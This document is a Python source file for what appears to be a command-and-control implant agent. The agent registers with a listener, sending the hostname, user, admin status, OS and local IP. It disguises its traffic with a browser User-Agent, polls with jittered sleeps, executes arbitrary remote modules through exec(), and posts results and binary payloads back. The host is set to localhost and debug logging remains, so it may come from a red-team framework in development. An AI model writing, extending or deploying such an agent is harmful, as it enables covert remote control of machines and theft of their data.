import ctypes
import email
import getpass
import json
import locale
import logging  # DEBUG
import os
import platform
import random
import socket
import time
import urllib.error
import urllib.request
import uuid
from email import policy

REMOTE_HOST = "127.0.0.1"
REMOTE_PORT = 1337
SLEEP_TIME = 1.0
SLEEP_TIME_JITTER = 0.5
TASKS_URL_PATHS = ["/tasks"]
RESULTS_URL_PATHS = ["/results"]
REGISTRATION_URL_PATHS = ["/register"]
EXTRA_HEADERS = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:146.0)"}
AGENT_TYPE = "eula_multi"


CAPABILITY_DISPATCH = {}


def sleep_random(sleep_time, sleep_time_jitter):
    jitter_range = sleep_time * sleep_time_jitter
    random_jitter = random.uniform(-jitter_range, jitter_range)
    time_to_sleep = sleep_time + random_jitter
    if time_to_sleep < 0:
        time_to_sleep = 0
    time.sleep(time_to_sleep)


class TaskLaunchMessage:
    def __init__(self, task_id, command, arguments, data, payload):
        self.task_id = task_id
        self.command = command
        self.arguments = arguments
        self.data = data
        self.payload = payload


class TaskInputMessage:
    def __init__(self, task_id, data, payload):
        self.task_id = task_id
        self.data = data
        self.payload = payload


class TaskPreemptedError(Exception):
    def __init__(self, task_launch_message):
        super().__init__(
            f"Task preempted by incoming launch message {task_launch_message.task_id}"
        )
        self.task_launch_message = task_launch_message


class CapabilityContext:
    def __init__(self, task_launch_message, connection):
        self.task_id = task_launch_message.task_id
        self.command = task_launch_message.command
        self.arguments = task_launch_message.arguments
        self.data = task_launch_message.data
        self.connection = connection


class ModuleLoader:
    def __init__(self):
        self._loaded_modules = {}

    def load_module(self, module_name, module_source_code):
        if module_name in self._loaded_modules:
            return {
                "success": False,
                "message": (
                    f"Failed to load module. Module '{module_name}' is already loaded."
                ),
                "data": {},
            }

        try:
            module_namespace = {}
            exec(module_source_code, module_namespace)
        except Exception as exc:
            return {
                "success": False,
                "message": f"Failed to load module. {exc}",
                "data": {},
            }

        try:
            self._loaded_modules[module_name] = module_namespace["Module"]()
        except KeyError:
            return {
                "success": False,
                "message": "Failed to load module. Module class not found in module",
                "data": {},
            }

        return {
            "success": True,
            "message": f"Loaded module '{module_name}'.",
            "data": {},
        }

    def unload_module(self, module_name: str):
        if module_name in self._loaded_modules:
            del self._loaded_modules[module_name]
            return {
                "success": True,
                "message": f"Unloaded module '{module_name}'.",
                "data": {},
            }
        else:
            return {
                "success": False,
                "message": (
                    f"Failed to unload module. Module '{module_name}' is not currently "
                    "loaded."
                ),
                "data": {},
            }

    def reload_module(self, module_name, module_source_code):
        if module_name not in self._loaded_modules:
            return {
                "success": False,
                "message": (
                    f"Failed to reload module. Module '{module_name}' is not currently "
                    "loaded."
                ),
                "data": {},
            }

        try:
            module_namespace = {}
            exec(module_source_code, module_namespace)
        except Exception as exc:
            return {
                "success": False,
                "message": f"Failed to reload module. {exc}",
                "data": {},
            }

        try:
            self._loaded_modules[module_name] = module_namespace["Module"]()
        except KeyError:
            return {
                "success": False,
                "message": "Failed to reload module. Module class not found in module",
                "data": {},
            }

        return {
            "success": True,
            "message": f"Reloaded module '{module_name}'.",
            "data": {},
        }

    def run_module(self, module_name, context):
        self._loaded_modules[module_name].run_module(context=context)

    def get_loaded_module_names(self):
        return list(self._loaded_modules.keys())


class Connection:
    def __init__(
        self,
        remote_host,
        remote_port,
        sleep_time,
        sleep_time_jitter,
        tasks_url_paths,
        results_url_paths,
        registration_url_paths,
    ):
        self.remote_host = remote_host
        self.remote_port = remote_port
        self.sleep_time = sleep_time
        self.sleep_time_jitter = sleep_time_jitter
        self.tasks_url_paths = tasks_url_paths
        self.results_url_paths = results_url_paths
        self.registration_url_paths = registration_url_paths

        host = (
            f"[{self.remote_host}]"
            if ":" in self.remote_host and not self.remote_host.startswith("[")
            else self.remote_host
        )
        self._listener_base_url = f"http://{host}:{self.remote_port}"
        self._agent_id = None

    def register_with_listener(self, agent_data):
        register_request = urllib.request.Request(
            f"{self._listener_base_url}{random.choice(self.registration_url_paths)}",
            data=json.dumps(agent_data).encode(),
            method="POST",
            headers=EXTRA_HEADERS,
        )
        with urllib.request.urlopen(register_request, timeout=30) as agent_id_response:
            agent_id = json.loads(agent_id_response.read().decode())["agent_id"]
        self._agent_id = agent_id
        return agent_id

    def _get_task_message_from_listener(self):
        if self._agent_id is None:
            raise RuntimeError("Agent not registered with listener")

        while True:
            get_task_message_request = urllib.request.Request(
                f"{self._listener_base_url}{random.choice(self.tasks_url_paths)}",
                headers={**EXTRA_HEADERS, "Cookie": self._agent_id},
            )
            with urllib.request.urlopen(get_task_message_request, timeout=30) as resp:
                if resp.status != 200:
                    sleep_random(self.sleep_time, self.sleep_time_jitter)
                    continue

                body = resp.read()
                content_type = (
                    resp.headers.get_content_type()
                )  # 'application/json' or 'multipart/mixed'

                if content_type == "application/json":
                    task_message_json = json.loads(body)
                    payload = None
                elif content_type.startswith("multipart/"):
                    # body alone has no headers, so prepend the Content-Type line
                    # (with boundary) that the email parser needs to split parts
                    header = (
                        f"Content-Type: {resp.headers['Content-Type']}\r\n\r\n".encode(
                            "ascii"
                        )
                    )
                    msg = email.message_from_bytes(header + body, policy=policy.default)

                    task_message_json = None
                    payload = None
                    for part in msg.iter_parts():
                        name = part.get_param("name", header="Content-Disposition")
                        if name == "json":
                            task_message_json = json.loads(
                                part.get_payload(decode=True)
                            )
                        elif name == "payload":
                            payload = part.get_payload(decode=True)
                        else:
                            raise RuntimeError(f"Unexpected part name: {name}")
                    if task_message_json is None:
                        raise ValueError("Multipart response missing 'json' part")
                else:
                    raise ValueError(f"Unexpected content type: {content_type}")

            logging.debug("GET %s", task_message_json)  # DEBUG
            if "command" in task_message_json and "arguments" in task_message_json:
                return TaskLaunchMessage(
                    task_message_json["task_id"],
                    task_message_json["command"],
                    task_message_json["arguments"],
                    task_message_json["data"],
                    payload,
                )

            return TaskInputMessage(
                task_message_json["task_id"],
                task_message_json["data"],
                payload,
            )

    def get_task_message_from_listener(self):
        return self._get_task_message_from_listener()

    def get_task_launch_message_from_listener(self):
        while True:
            task_message = self._get_task_message_from_listener()
            if isinstance(task_message, TaskLaunchMessage):
                return task_message
            logging.warning(  # DEBUG
                f"Ignoring stray {type(task_message).__name__} for task "  # DEBUG
                f"{task_message.task_id} while waiting for a launch message"  # DEBUG
            )  # DEBUG

    def get_task_input_message_from_listener(self, expected_task_id=None):
        while True:
            task_message = self._get_task_message_from_listener()
            if isinstance(task_message, TaskLaunchMessage):
                raise TaskPreemptedError(task_launch_message=task_message)
            if (
                expected_task_id is not None
                and task_message.task_id != expected_task_id
            ):
                logging.warning(  # DEBUG
                    f"Ignoring stray TaskInputMessage for task {task_message.task_id} "  # DEBUG
                    f"while running {expected_task_id}"  # DEBUG
                )  # DEBUG
                continue
            return task_message

    def post_task_message_to_listener(
        self, task_id, success, message="", data=None, payload=None
    ):
        if data is None:
            data = {}
        if self._agent_id is None:
            raise RuntimeError("Agent not registered with listener")

        task_output_message_json = {
            "task_id": task_id,
            "success": success,
            "message": message,
            "data": data,
        }

        if payload is not None:
            # Generate a unique boundary
            boundary = str(uuid.uuid4())

            # Define the Content-Type header
            headers = {
                **EXTRA_HEADERS,
                "Cookie": self._agent_id,
                "Content-Type": f"multipart/form-data; boundary={boundary}",
            }

            # Construct the body as bytes
            body = []

            # JSON Metadata
            body.append(f"--{boundary}".encode())
            body.append(b'Content-Disposition: form-data; name="json"')
            body.append(b"Content-Type: application/json")
            body.append(b"")  # Blank line before data
            body.append(json.dumps(task_output_message_json).encode("utf-8"))

            # Binary Data
            body.append(f"--{boundary}".encode())
            body.append(b'Content-Disposition: form-data; name="payload"')
            body.append(b"Content-Type: application/octet-stream")
            body.append(b"")  # Blank line before data
            body.append(payload)

            # Close the request
            body.append(f"--{boundary}--".encode())
            body.append(b"")

            # Join all parts with CRLF
            data = b"\r\n".join(body)
        else:
            data = json.dumps(task_output_message_json).encode()
            headers = {
                **EXTRA_HEADERS,
                "Cookie": self._agent_id,
                "Content-Type": "application/json",
            }

        with urllib.request.urlopen(
            urllib.request.Request(
                f"{self._listener_base_url}{random.choice(self.results_url_paths)}",
                data=data,
                headers=headers,
                method="POST",
            ),
            timeout=30,
        ):
            pass
        logging.debug(  # DEBUG
            f"POST {task_output_message_json} {len(payload) if payload else 0} "  # DEBUG
            "payload byte(s)"  # DEBUG
        )  # DEBUG


class Agent:
    def __init__(
        self,
        connection,
        module_loader,
    ):
        self.connection = connection
        self.module_loader = module_loader
        self.capability_dispatch = dict(CAPABILITY_DISPATCH)

    def _sleep(self):
        sleep_random(self.connection.sleep_time, self.connection.sleep_time_jitter)

    def run_agent(self):
        def get_is_admin():
            try:
                return os.getuid() == 0
            except AttributeError:
                try:
                    return ctypes.windll.shell32.IsUserAnAdmin() != 0
                except Exception:
                    return False

        def get_local_ip():
            test_socket = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            test_socket.settimeout(0)
            try:
                test_socket.connect(("10.254.254.254", 1))
                local_ip = test_socket.getsockname()[0]
            except Exception:
                local_ip = "127.0.0.1"
            finally:
                test_socket.close()
            return local_ip

        def get_user():
            try:
                return getpass.getuser()
            except Exception:
                return None

        agent_data_querying_functions = {
            "agent_type": lambda: AGENT_TYPE,
            "supported_capabilities": lambda: sorted(self.capability_dispatch.keys()),
            "user": get_user,
            "is_admin": get_is_admin,
            "os": lambda: platform.system() + " " + platform.release(),
            "version": platform.version,
            "arch": platform.machine,
            "pid": os.getpid,
            "locale": lambda: " ".join(str(x) for x in locale.getlocale()),
            "local_ip": get_local_ip,
            "hostname": platform.node,
        }
        agent_data = {}
        for data_name, data_function in agent_data_querying_functions.items():
            try:
                agent_data[data_name] = data_function()
            except Exception as exc:
                logging.error(exc, exc_info=exc)  # DEBUG
                pass

        while True:
            try:
                while True:
                    try:
                        self.connection.register_with_listener(agent_data=agent_data)
                        break
                    except urllib.error.URLError:
                        self._sleep()

                pending_launch = None
                while True:
                    try:
                        if pending_launch is not None:
                            task_launch_message = pending_launch
                            pending_launch = None
                        else:
                            task_launch_message = (
                                self.connection.get_task_launch_message_from_listener()
                            )
                    except urllib.error.HTTPError as exc:
                        if exc.code == 401:
                            break
                        logging.error(exc, exc_info=exc)  # DEBUG
                        self._sleep()
                        continue
                    except urllib.error.URLError as exc:
                        logging.error(exc, exc_info=exc)  # DEBUG
                        self._sleep()
                        continue

                    disconnect = False
                    command = task_launch_message.command
                    capability_context = CapabilityContext(
                        task_launch_message=task_launch_message,
                        connection=self.connection,
                    )

                    try:
                        if command in self.capability_dispatch:
                            if command == "disconnect":
                                disconnect = self.capability_dispatch[command](
                                    capability_context
                                )
                            else:
                                self.capability_dispatch[command](capability_context)
                        else:
                            self.module_loader.run_module(
                                module_name=command,
                                context=capability_context,
                            )
                    except TaskPreemptedError as exc:
                        logging.info(  # DEBUG
                            f"Task {capability_context.task_id} preempted by "  # DEBUG
                            f"incoming launch {exc.task_launch_message.task_id}"  # DEBUG
                        )  # DEBUG
                        pending_launch = exc.task_launch_message
                        continue
                    except urllib.error.HTTPError as exc:
                        if exc.code == 401:
                            break
                        logging.error(exc, exc_info=exc)  # DEBUG
                    except urllib.error.URLError as exc:
                        logging.error(exc, exc_info=exc)  # DEBUG
                        pass
                    except Exception as exc:
                        logging.error(exc, exc_info=exc)  # DEBUG
                        try:
                            self.connection.post_task_message_to_listener(
                                task_id=capability_context.task_id,
                                success=False,
                                message=(
                                    f"Failed to run command '{command}'. "
                                    f"{exc.__class__.__name__}: {exc}"
                                ),
                                data={
                                    "type": exc.__class__.__name__,
                                    "message": str(exc),
                                },
                            )
                        except urllib.error.HTTPError as post_exc:
                            if post_exc.code == 401:
                                break
                            logging.error(post_exc, exc_info=post_exc)  # DEBUG
                        except urllib.error.URLError as post_exc:
                            logging.error(post_exc, exc_info=post_exc)  # DEBUG
                            pass
                    if disconnect:
                        break
                    self._sleep()
            except Exception as exc:
                logging.error(exc, exc_info=exc)  # DEBUG
                self._sleep()


def main():
    logging.basicConfig(level=logging.DEBUG)  # DEBUG
    connection = Connection(
        remote_host=REMOTE_HOST,
        remote_port=REMOTE_PORT,
        sleep_time=SLEEP_TIME,
        sleep_time_jitter=SLEEP_TIME_JITTER,
        tasks_url_paths=TASKS_URL_PATHS,
        results_url_paths=RESULTS_URL_PATHS,
        registration_url_paths=REGISTRATION_URL_PATHS,
    )
    module_loader = ModuleLoader()
    agent = Agent(connection=connection, module_loader=module_loader)
    agent.run_agent()


if __name__ == "__main__":
    main()
